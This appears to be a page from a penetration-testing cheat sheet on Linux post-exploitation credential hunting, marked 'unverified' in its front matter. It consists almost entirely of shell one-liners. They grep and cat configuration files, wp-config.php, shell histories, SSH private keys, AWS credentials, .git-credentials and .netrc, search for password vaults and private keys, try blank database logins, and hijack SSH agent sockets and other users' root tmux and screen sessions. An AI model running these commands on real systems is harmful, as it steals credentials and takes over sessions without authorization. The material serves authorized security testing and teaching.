---
title: Credential and secret hunting
description: Search configuration files, keys, shell histories and backups for credentials, and hijack SSH agents and tmux or screen sessions.
status: unverified
origin: privilege-escalation/linux-privesc.md §12, §14
related:
  - post-exploitation/credential-looting
  - windows-privilege-escalation/credential-hunting
---

```bash
grep -RiaE "password|passwd|pwd|secret|api[_-]?key|token" /etc /opt /var/www /home 2>/dev/null
find / -name "*.conf" -o -name "*.config" -o -name "*.env" 2>/dev/null
cat ~/.ssh/id_* ~/.ssh/authorized_keys 2>/dev/null
find / -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" 2>/dev/null
cat ~/.aws/credentials ~/.git-credentials ~/.netrc 2>/dev/null
cat /var/www/html/wp-config.php /var/www/*/config*.php 2>/dev/null   # DB creds
history; cat /home/*/.*history 2>/dev/null
find / -name "*.bak" -o -name "*.old" -o -name "*.save" 2>/dev/null
mysql -u root -p''; psql -U postgres                 # try blank/reused creds
```

## SSH / tmux / screen hijacking

```bash
# SSH agent forwarding left open
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.NNN ssh-add -l
# Attach to another user's root tmux/screen if the socket is accessible
screen -ls ; screen -x root/<session>
tmux -S /tmp/tmux-0/default attach
```

## Mail, backups, and juicy files

```bash
ls -la /var/mail /var/spool/mail
find / \( -name "*.bak" -o -name "*.old" -o -name "*~" -o -name "*.save" \) 2>/dev/null
find / -name "authorized_keys" -o -name "*.kdbx" -o -name "*.ovpn" 2>/dev/null
grep -RiaE "BEGIN (RSA|OPENSSH|EC) PRIVATE KEY" / 2>/dev/null
```
